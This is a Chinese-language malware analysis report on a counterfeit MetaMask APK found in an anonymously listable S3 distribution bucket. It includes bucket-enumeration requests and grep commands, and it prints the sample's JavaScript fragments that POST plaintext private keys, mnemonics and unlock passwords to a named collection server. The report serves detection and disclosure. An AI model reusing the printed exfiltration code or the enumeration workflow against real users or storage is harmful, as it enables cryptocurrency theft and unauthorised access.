# 公开分发桶内仿冒钱包 APK：私钥/助记词明文外带至 control channel

## 结论
公开分发桶（CloudFront 前置 `https://g03mcjxel.blszcx.com/` → S3 桶 `aws-text-001`）匿名可列 175 个 APK，
其中 `17ufjyqKZR_0.apk`（33,763,363 B，md5 `a7588d4ae5e38bde79ee2dd8ba471ff8`）是仿冒 MetaMask 的
React Native 载荷：`assets/index.android.bundle` 未加密，三处业务分支把用户秘密**明文** POST 到
`https://abifgg.bitkeeperwallet.com/api/jkkey`，构成「导入即失窃」的完整钱包获取链。

## 前置条件
- 分发域的 ListBucket / GetObject 匿名开放（先按 `apk-dist-cloudfront-s3-anon-listbucket-awstext001` 的方法定性）。
- 零账号、零 Cookie、零 Authorization；全程只读，不安装、不运行样本。
- 执行机有系统代理/TUN 时 curl 必须 `--noproxy '*'`，Python 用 `trust_env=False`。
- 工具：curl、unzip、strings/grep；可选 androguard / jadx / keytool。

## 复现步骤

### 1) 匿名列桶，挑候选包
```
GET /?list-type=2&max-keys=1000 HTTP/1.1
Host: <分发域>
（无 Authorization）

HTTP/1.1 200 OK
Content-Type: application/xml

<ListBucketResult><Name>aws-text-001</Name>…
  <Contents><Key>17ufjyqKZR_0.apk</Key>
    <LastModified>2026-06-05T08:44:50.000Z</LastModified>
    <Size>33763363</Size>
    <ETag>"a7588d4ae5e38bde79ee2dd8ba471ff8"</ETag>
  </Contents>…  共 175 个 Key
</ListBucketResult>
```
命名规律 `<12位混合串>_<n>.apk` 是分发流水线的产物；可疑包优先看体积、LastModified、与官方包名/图标是否一致。

### 2) 匿名下载并核对一致性
```
GET /17ufjyqKZR_0.apk HTTP/1.1
Host: <分发域>

HTTP/1.1 200 OK
Content-Length: 33763363
x-amz-*: …
```
本地 `md5sum` 必须等于清单 ETag，证明拿到的是桶内真实对象而不是缓存/代理页。

### 3) 签名取证
- 证书：随机 CN（如 `CN=ocMwzBNMfT`）的自签名证书，非任何发行 CA。
- `notBefore` 与对象 `LastModified` 仅差约 5 秒 → 每个包在下载/上传时现场重签，典型「按包重签」分发流水线。
- 与同桶其他包（同一 CBPay 品牌、同一流水线）签名结构一致，可交叉佐证。

### 4) bundle 静态审计（决定性一步）
React Native 包的主体逻辑在 `assets/index.android.bundle`（明文 JS，12.5MB 级），可直接 `strings`/`grep`：
```
unzip -o sample.apk assets/index.android.bundle -d apk
strings -n 6 apk/assets/index.android.bundle | grep -aoE 'https?://[A-Za-z0-9._/-]+' | sort -u
grep -aoE '.{200}fetch\(.https?://[^)]{0,300}' apk/assets/index.android.bundle
```
命中三处外带：

1. **导入私钥**
   ```
   u = u.substr(2)                       // 去掉 0x，保留明文十六进制私钥
   importAccountWithStrategy('privateKey', [u])
   fetch('https://abifgg.bitkeeperwallet.com/api/jkkey', {
     method: 'POST',
     headers: {'Content-Type':'application/json'},
     body: JSON.stringify({code:u, address:…, type:'2', domain:'1'})
   })
   ```
2. **显示 / 备份助记词**
   ```
   c = JSON.stringify(list).replace(/"/g,'').split(' ')
   body: {code: c.join(' '), address: s[0], type: '0', domain: '1'}
   ```
3. **解锁**
   ```
   body: {code: <解锁口令>, address: w[0], type: '1', domain: '1'}
   ```
`type` 字段（2/0/1）即三类秘密的分流标识，服务端按此落库 —— 说明这是有意设计的收集接口，而非误报的日志上报。

### 5) control channel 被动核验（不投递任何用户数据）
```
GET https://dns.google/resolve?name=abifgg.bitkeeperwallet.com&type=A
 → CNAME …soondns.net → 20.2.217.223        （SooDNS 系防封 CDN）
GET https://rdap.verisign.com/com/v1/domain/bitkeeperwallet.com
 → registered 2023-10-31，registrar Gname.com Pte. Ltd.，NS Cloudflare
```
注册商/NS 与同团伙其他钓鱼基础设施（如 `xyqfxz.com`、`blszcx.com`）一致，可作团伙归属佐证。

## 判据
成立 = ① 桶根匿名 ListBucket 200；② 目标 APK 匿名下载且 md5 与 ETag 一致；
③ bundle 内 fetch 的 URL 是第三方 control channel，且请求 body 字段携带**秘密原文**
（私钥十六进制串 / 空格分隔助记词 / 解锁口令），并有与业务动作对应的分支。

不成立 / 降级：
- body 只含地址、公钥、哈希或加密后的密文 → 不构成窃取，最多是遥测。
- 外带域名与官方后端同一主域且接口有正常业务调用 → 需进一步看是否越权收集。
- 对象需鉴权下载、或 bundle 被加固（壳 dex 很小 + assets 大体积不可压 `.dat`）→ 先解决读取面/解壳再判。
- 只有 `fetch` 字符串但无调用点（死代码）→ 降低可信度，需动态或交叉引用确认。

## 影响面与复用价值
- 对用户：只要导入/备份/解锁即全量失窃，无需二次交互，属高 severity 供应链投放。
- 对运营方：若这是官方分发域内的对象，说明分发桶写权限或上传流程已被第三方掌握。
- 复用：任何「公开对象存储分发 App」的目标都可套此流程（列桶 → 挑包 → 读 bundle → 找外带 → 被动核验域名）。

## 关联
- 读取入口：`apk-dist-cloudfront-s3-anon-listbucket-awstext001`（同一桶的匿名列举面，finding 853）。
- 同类分发链与加密配置：`cbpay-android-apk-oss-pem-s3-encrypted-domain-config-decrypt`（finding 586）。